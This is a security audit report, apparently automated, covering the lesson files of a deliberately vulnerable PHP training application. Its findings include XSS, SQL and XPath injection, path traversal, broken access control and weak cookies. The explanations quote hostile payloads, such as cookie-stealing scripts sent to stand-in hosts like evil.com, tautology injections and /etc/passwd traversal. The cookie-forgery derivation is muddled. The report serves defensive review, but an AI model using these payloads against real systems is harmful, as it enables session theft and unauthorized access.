
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in lesson output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into an HTML string that is appended to `$this->htmlContent` (line 87) and rendered to the page, with no HTML-encoding (e.g. `htmlspecialchars`). An attacker can submit a crafted POST request with `user` or `resource` containing `<script>...</script>` or event-handler payloads (e.g. `resource=<img src=x onerror=alert(document.cookie)>`), and the injected JavaScript executes in the browser of anyone viewing the resulting page. Since the value is reflected from the request, an attacker can deliver the payload via a crafted link/form (CSRF-style auto-submitting form) to execute arbitrary JavaScript in the victim's session — stealing session cookies, performing actions on behalf of the victim, or defacing the lesson page. The fix is to escape both values with `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` before interpolation.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on "Delete" action (broken business layer access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862 (Missing Authorization) / CWE-285 (Improper Authorization)
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only server-side restriction on the delete operation is "cannot delete yourself". The role check (`$loggedInUserRole == "employee"`) is used solely to mark the lesson complete — it never blocks the deletion. The UI only renders the "Delete" button for admins (line 191-197), but the server trusts the submitted `action` parameter. Any authenticated low-privileged user (e.g., employee `larry`) can craft a POST request with `action=Delete` and `user=<any id>` (including the admin's id) and delete arbitrary accounts, causing full data destruction and denial of service. Authorization must be enforced server-side based on the session role, not on which UI controls were rendered.

### [HIGH] Missing authorization on "View" action — horizontal privilege escalation exposing PII
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `205`)
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```php
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Salary</th><td>$userDetails[salary]</td>
    ...
    <th>Credit Card</th><td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` fetches and renders the profile of whatever `user` id is posted, with no check that the logged-in user is allowed to view that record. Although the UI restricts employees to their own record (line 168-170), an employee can simply POST `action=View&user=7` to retrieve any user's salary, address, phone number and full credit card number. This is a direct Insecure Direct Object Reference leading to disclosure of sensitive financial PII of all users in the system.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (and `301`, `307-321`)
- **CWE**: CWE-256 (Unprotected Storage of Credentials)
- **Evidence**:
```php
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
return (count($userResult) > 0 ? 1: 0);
```
```php
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are stored as plaintext in the database (seeded with trivial values like `'larry'`, `'john'`) and authentication is performed by direct plaintext comparison. Anyone with read access to the database (e.g., via any SQL injection or backup leak elsewhere in the application) obtains every user's credentials. Passwords should be hashed with a strong KDF (bcrypt/Argon2) and verified with a constant-time comparison.

### [LOW] State-changing actions lack CSRF protection
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:83-107`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```php
} elseif (isset($_POST['action'])) {    //Form of screen 2
    if ($_POST['action'] == "Logout") {
        $this->logout();
    } elseif ($_POST['action'] == "View") {
        ...
    } elseif ($_POST['action'] == "Delete") {
```
- **Explanation**: The destructive `Delete` action and authentication state changes (`Logout`) are processed from plain POST parameters with no CSRF token or same-origin validation. An attacker can host a page that auto-submits a form to this endpoint while the victim is logged in, silently deleting arbitrary user accounts (compounding the missing-authorization flaw above, since the victim's session role is never checked).

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Authentication bypass via fail-open exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288 (also CWE-754 – improper handling of exceptional conditions)
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session entry (`login`) is written *before* the credential check (line 76). If the credential check throws any exception (e.g. by omitting the `password` parameter, sending unexpected types such as `username[]=<value>`, or otherwise forcing an error in the comparison), the `catch` block treats the failure as a successful login: the session is never deleted and the lesson is marked completed. An attacker who never knows the password authenticates simply by forcing an error during the check — the classic "fail open" flaw where the error path grants access instead of denying it.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (stored in the session at line 76) and is interpolated into HTML without `htmlspecialchars()` or any output encoding. An attacker submits a username such as `<script>document.location='//evil.com/?c='+document.cookie</script>`. Combined with the fail-open flaw above (or simply because the session is saved before validation), the payload persists in the session and executes in the victim's browser when the welcome page renders, allowing session/cookie theft or page defacement. A crafted auto-submitting form can be used to deliver this CSRF-style attack to another user of the application.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in source in plaintext and compared with a direct string equality check (no hashing). Anyone with access to the source (or the public repository) obtains working credentials. This is an intentional part of the training lesson, but in any real deployment it constitutes a concrete credential-disclosure weakness; production code should store salted password hashes and never embed credentials in source.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Missing access control on administrative configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-862 (Missing Authorization) / CWE-425 (Direct Request ('Forced Browsing'))
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
```php
private function showConfig()
{
    $this->removeHTMLContent();
    $this->htmlContent .= "<h4>Welcome to the configuration page. You can reset the admin password</h4>";
}
```
- **Explanation**: The configuration page is served to any user whose request URL merely ends in `/conf`, with no authentication or authorization check of any kind (no session/role verification before `showConfig()` is invoked). An unauthenticated attacker can directly browse to the guessable `/conf` URL and reach the admin configuration functionality, which per the rendered content permits resetting the admin password — a complete broken-access-control bypass leading to administrative account takeover. Note: this appears to be an intentionally vulnerable training lesson (WebGoat-style "Forced Browsing" challenge); if this code ships in a production-facing deployment rather than an isolated challenge sandbox, the severity is real and the lesson endpoint must not be exposed.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unescaped user input in password recovery response
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`/template escaping). An attacker can craft a POST request (e.g., via auto-submitting form on an attacker-controlled page or a crafted link combined with a form auto-submission) with `username=<script>document.location='//evil/?c='+document.cookie</script>` and `color=green`; the injected script executes in the browser of anyone viewing the rendered response, enabling cookie/session theft or actions under the victim's session. Note the payload persists in the page only for that request (reflected), but it is trivially exploitable via CSRF-style auto-submitting pages.

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The administrative username and its plaintext password are embedded as constants in the source code. Anyone with read access to the repository or the deployed source (source disclosure, directory listing, VCS leak) obtains valid `admin` credentials for the application. Additionally, the "forgot password" flow itself (line 81) discloses the *actual plaintext password* to the requester instead of issuing a reset token, meaning anyone who guesses/brute-forces the weak secret question ("favorite color", only a handful of guesses) gains the real admin password — an insecure password-recovery design (CWE-640) that bypasses authentication entirely.

### [LOW] No rate limiting or lockout on authentication check
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The secret-question check accepts unlimited attempts with no throttling, CAPTCHA, or account lockout. Since the "secret" (favorite color) has a very small keyspace, an attacker can brute-force the combination in a handful of automated requests and, combined with the plaintext password disclosure above, fully compromise the `admin` account.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which carries a session-identifier-like value (`SESSION-123456678`), is explicitly set with the `HttpOnly` flag set to `false`. Any XSS vulnerability on the site (or on any subdomain that can inject script) allows JavaScript such as `document.cookie` to read the cookie and exfiltrate it to an attacker, enabling session hijacking. The code only enables `HttpOnly` (line 76) after the user explicitly toggles the option via `$_POST['httpOnly']`, so by default the session value is exposed to client-side script. The flag should always be enabled for session cookies, never toggled based on user input.

### [LOW] Hardcoded static session token value
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The session cookie value is a fixed, hard-coded string (`SESSION-123456678`) rather than a cryptographically random per-session token. Every user receives the same "session" value, so possession of this static value grants nothing unique to authenticate — an attacker who learns it (trivially, since it is not HttpOnly per the issue above) can replay it. Session identifiers must be generated with a CSPRNG (e.g., `session_regenerate_id()` / `random_bytes()`) and be unique per session.

## challenges/single/HiddenFields/index.php

### [HIGH] Client-side controlled price used for server-side transaction (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472 (External Control of Assumed-Immutable Web Parameter)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is submitted by the client (via a hidden form field) and the server trusts it when computing the amount charged to the user's credit card. An attacker can intercept the request (e.g., with a proxy) and tamper with the `price` parameter to any value — including `0`, a negative number, or an arbitrarily low price — and the server will charge that tampered amount. This is a classic "hidden field manipulation" flaw: any value derived from client input (price) must be validated server-side against a trusted source (e.g., a server-side product catalog), never taken from a hidden HTML field, which is fully user-controllable. Note: this vulnerability is intentional here, as the file is a deliberately vulnerable training lesson ("Exploiting Hidden Fields"), but the code pattern itself is a real, exploitable business-logic flaw.

(No XSS is reportable on line 66: `$amountCharged` is the result of an arithmetic multiplication, so PHP coerces both operands to numbers and the echoed value is always numeric.)

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` parameter is reflected directly into the HTML page (`$this->htmlContent .= " $userName";`) without any output encoding (`htmlspecialchars`, etc.). The only transformation applied is replacing `\n` with `<br>` when the "success" condition is met — this does not sanitize anything and, in fact, injects raw HTML. An attacker can submit `username=<script>document.location='//evil.com/?c='+document.cookie</script>` (or any HTML/JS payload, with or without newlines) and have arbitrary JavaScript execute in the browser of any user who views the page, enabling session hijacking, credential theft, or defacement. Since the lesson is intentionally about CRLF injection, the `\n`-containing payloads that "solve" the lesson are echoed as raw HTML too, so even the intended success path reflects unsanitized markup. The value should be HTML-encoded with `htmlspecialchars($userName, ENT_QUOTES, 'UTF-8')` before being appended to the page (with `<br>` appended separately rather than replacing newlines in the raw value).

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via unparameterized query concatenation
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The user-supplied `$_POST['station']` value is passed directly as `$id` and concatenated into the SQL statement without any parameterization, casting, or escaping. An attacker can submit `station = 101 OR 1 = 1` (as the lesson's own hints confirm) to alter the query logic and dump all records. Beyond the intended tautology attack, the same injection point allows UNION-based attacks to read data from other tables in the database reachable by the application's DB user (e.g., `UNION SELECT ... FROM users`), and boolean/error-based blind injection to enumerate schema and data. The correct fix is a prepared statement: `\jf::SQL("SELECT * FROM ".self::TABLE_NAME." WHERE station = ?", array($id))`.

### [MEDIUM] Reflected XSS of unsanitized POST input
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a link or auto-submitting form posting `station = <script>document.location='//evil.example/?c='+document.cookie</script>`; when a victim submits the form, the injected script executes in the context of the application origin, enabling session/cookie theft and actions performed as the victim (e.g., triggering `reset()` or completing lessons on their behalf). The same encoding requirement applies to the DB-derived values echoed at lines 69 and 109–116, which are rendered unescaped into HTML.

_No other vulnerabilities found._

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Arbitrary file read via path traversal in `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory and passed to `file_get_contents()` without any validation, canonicalization, or `realpath()`/`basename()` check. An attacker can submit `file=../../../../etc/passwd` (or any path such as application config files containing credentials, e.g. `../../../../../etc/shadow` if readable, or the application's own source/secret files) in a crafted POST request. The check on line 95 (`strpos($fileName, "/") != false`) only marks the lesson "completed"; it does not block the read, and it is trivially bypassed anyway (e.g. `..\/` or a leading traversal without a slash pattern it fails to match). Impact: disclosure of arbitrary files readable by the web-server user, including source code and secrets.

### [MEDIUM] Reflected XSS via unescaped echo of user-controlled file name
- **File**: `challenges/single/PathBasedAccessControl/index.php:91` (also line 77)
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw `$_POST['file']` value is interpolated into the HTML response without `htmlspecialchars()` (same for `$file` in the `<option>` on line 77). Because the value is only rendered after `file_exists()` succeeds, an attacker must point the traversal at an existing path, but the payload can still be embedded in a path segment that resolves — e.g. submitting a traversal path containing HTML/JS in a directory component that still resolves to a real file on systems/layers that normalize the path differently than `file_exists()` (or by referencing an attacker-influenceable filename). Any victim tricked into submitting such a POST (or an auto-submitting form on an attacker page) gets JavaScript executed in the context of the application session. All user input echoed into HTML should be HTML-encoded.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized email content
- **File**: `challenges/single/SessionFixation/index.php:79,148`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The attacker-controlled `$_POST['content']` is stored server-side in the session and later echoed directly into the HTML page without any escaping (no `htmlspecialchars`/`htmlentities`). The only validation is `strpos($_POST['content'], "?SID=")`, which is trivially satisfied by appending `?SID=x` to a payload, e.g. `<script>alert(document.cookie)</script>?SID=x`. The injected script then executes in the browser of any user who views stage 2 (including the victim whose session the attacker is trying to fixate), enabling session hijacking, cookie theft, or defacement. This is a stored XSS because the payload persists in the session and is re-rendered on every stage-2 page load.

### [MEDIUM] Reflected XSS via unescaped `Host` header and `REQUEST_URI` in HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126,128`
- **CWE**: CWE-80
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
$this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is attacker-controlled via the `Host` request header, and `$_SERVER['REQUEST_URI']` reflects the raw request path/query string. Neither value is HTML-escaped before being interpolated into a single-quoted `href` attribute. An attacker can send a request such as `GET /?x'><script>alert(1)</script>` (or forge the `Host` header) so that the quote breaks out of the attribute context and injects arbitrary script into the rendered page. Since the malicious URL can be sent to a victim (e.g., as the "link in the mail" the lesson encourages users to click), this is a reflected XSS vector.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in plaintext in the source and are additionally disclosed in a hint string at line 67 (`'Stage 3: Log in as Jane with user name jane and password tarzan'`). If this pattern is reused for real accounts or the credentials match production systems, it allows anyone with source access (or anyone reading the hints) to authenticate. Severity is low here because the credentials are part of the lesson scenario, but hardcoded plaintext credentials are a concrete security weakness.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie (reversible "encoding" instead of cryptographic signing)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91-99` (and `:131-138`)
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327
- **Evidence**:
```
        if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
            $this->showWelcomeMessage(self::USERNAME1);
        } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
            $this->showWelcomeMessage(self::USERNAME2);
        } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
            // If the cookie is correctly guessed
            $this->showWelcomeMessage(self::USERNAME3);
            $this->setCompleted(true);
        }
```
- **Explanation**: The "encoded" cookie value is produced by a trivially reversible transformation (increment each character by one, then reverse the string — see `encode()` at line 131). There is no secret key, MAC, or signature, so anyone who knows the scheme can forge a valid cookie for any account, including `alice` (the value for which `setCompleted(true)` is granted), without ever authenticating. An attacker simply computes `strrev("alice12345" with each char +1)` = `"54321efjmcpb"` reversed appropriately and sets `AuthCookie` to that value to gain authenticated access. The correct fix is an HMAC-signed, server-side-validated session token.

### [HIGH] Hardcoded credentials and static secret salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (each username doubles as its password, see lines 71 and 74), and the "secret" salt used to build the auth cookie are all hard-coded in source control. Anyone with access to the codebase (or the public repository) learns valid credentials and the cookie derivation input, enabling authentication bypass and offline forgery of session tokens. Secrets and credentials must be stored outside the source (e.g., environment/secret store) and passwords must not equal usernames.

### [MEDIUM] Authentication cookie set without HttpOnly/Secure flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72` (also `:75`, `:84`)
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: `setcookie()` is called without the `HttpOnly`, `Secure`, or `SameSite` attributes. The session/auth cookie is therefore readable by JavaScript (stealable via any XSS, e.g. a compromised lesson page or injected script) and will be transmitted over plain HTTP. Cookies representing authentication state should be set with `setcookie($name, $value, ['httponly' => true, 'secure' => true, 'samesite' => 'Lax'])`.

### [LOW] Session not invalidated server-side on logout
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:83-86`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
        if (isset($_POST['logout'])) {
            setcookie(self::AUTH_COOKIE, "", time() - 3600);
            unset($_COOKIE[self::AUTH_COOKIE]);
        }
```
- **Explanation**: Logout only clears the client-side cookie; the token itself remains valid forever because it is a deterministic, non-expiring value derived from a static username+salt. A captured or stolen `AuthCookie` value continues to grant access indefinitely with no way to revoke it. Tokens should be stored server-side (or carry an expiry and signature) so they can be invalidated.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied POST parameters `username` and `pass` are interpolated directly into the XPath expression without any sanitization, escaping, or use of parameterized queries (e.g., `XPathParameter`/`xpathQuote`-style helpers). An attacker can break out of the string literal and alter the query logic. For example, submitting `username = ' or 'a'='a` (or `username = ' or loginID!='` with any password) makes the predicate always true, causing the query to return all employee records. The code explicitly treats `count($employees) > 1` as a successful login (`setCompleted(true)` at line 78), so this bypasses authentication entirely. Additionally, the returned records (including `accountno` and `salary` fields) are rendered back to the attacker at lines 81–88, enabling authentication bypass and disclosure of the entire employee dataset stored in `employees.xml`. Even if this is an intentionally vulnerable training lesson, the injected expression is executed verbatim by `SimpleXMLElement::xpath()`, so the weakness is real and exploitable as shown.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized POST parameter
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML response without any output encoding (`htmlspecialchars`, template escaping, etc.). An attacker who submits a non-numeric value such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` causes the payload to be reflected into the rendered page and executed in the victim's browser context, allowing cookie theft (the lesson hints even reference disclosing the JSESSIONID cookie), session hijacking, and arbitrary DOM manipulation. Note: this flaw appears intentionally introduced as part of the XSS training lesson, but the code itself is genuinely exploitable as written; if this lesson code were reused outside the sandboxed challenge context, it constitutes a live reflected XSS. The fix is to encode `$pin` with `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')` before echoing it.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` (line 65) is stored in the database via `addMessage()` without any sanitization or encoding, and later rendered directly into the HTML page at line 78 with no `htmlspecialchars()`/output encoding. An attacker can submit a message such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` which is then persisted (stored XSS) and executed in the browser of every user who views the lesson page. Impact includes session hijacking/cookie theft, credential capture, defacement, and propagation of attacks to other authenticated users of the application. Even though this file is part of a security-training challenge where the XSS is the "lesson," the code as written is a genuine exploitable stored XSS in the rendered page.

### [LOW] Unauthenticated client-controlled lesson-completion flag
- **File**: `challenges/single/XSS2/index.php:68-71`
- **CWE**: CWE-807
- **Evidence**:
```php
if (isset($_POST['success'])) {     // If the submission is correct
    $this->setCompleted(true);
    $this->deleteMessages();    // Delete the messages so that it doesn't keep looping
}
```
- **Explanation**: The "success" decision is made purely on the presence of a client-controlled POST parameter (`$_POST['success']`) with no server-side validation that the lesson was actually solved. Any user can POST `success=1` to mark the lesson complete and to wipe the stored messages (affecting other users' lesson state via `deleteMessages()`). Impact is limited to tampering with training progress/state, hence LOW severity.

## challenges/single/XSS3/index.php

### [HIGH] Stored XSS via unsanitized user-supplied message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The `message` parameter is taken directly from the POST body and passed to `addMessage()` with no escaping, sanitization, or output encoding. The value is later rendered back into the lesson page, so an attacker can submit a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>` as `message`, which is then stored and executed in the browser of every user who views the page (stored XSS). Impact includes session hijacking, credential theft, and defacement. The input must be HTML-encoded on output (e.g., `htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')`) or sanitized with an allowlist.

### [LOW] Server-side completion state trusts an attacker-controlled POST flag
- **File**: `challenges/single/XSS3/index.php:65`
- **CWE**: CWE-807
- **Evidence**:
```php
if (isset($_POST['success'])) {     // If the submission is correct
    $this->setCompleted(true);
}
```
- **Explanation**: Whether the lesson is marked "completed" is decided solely by the presence of a client-supplied `success` parameter, with no server-side verification that the challenge was actually solved. Any user can send `POST ...?...&success=1` (with or without a valid solution) to mark the lesson as completed, defeating the integrity of progress tracking. The completion decision should be validated server-side (e.g., verify the submitted answer/token against the expected solution) rather than trusting a client-controlled boolean.
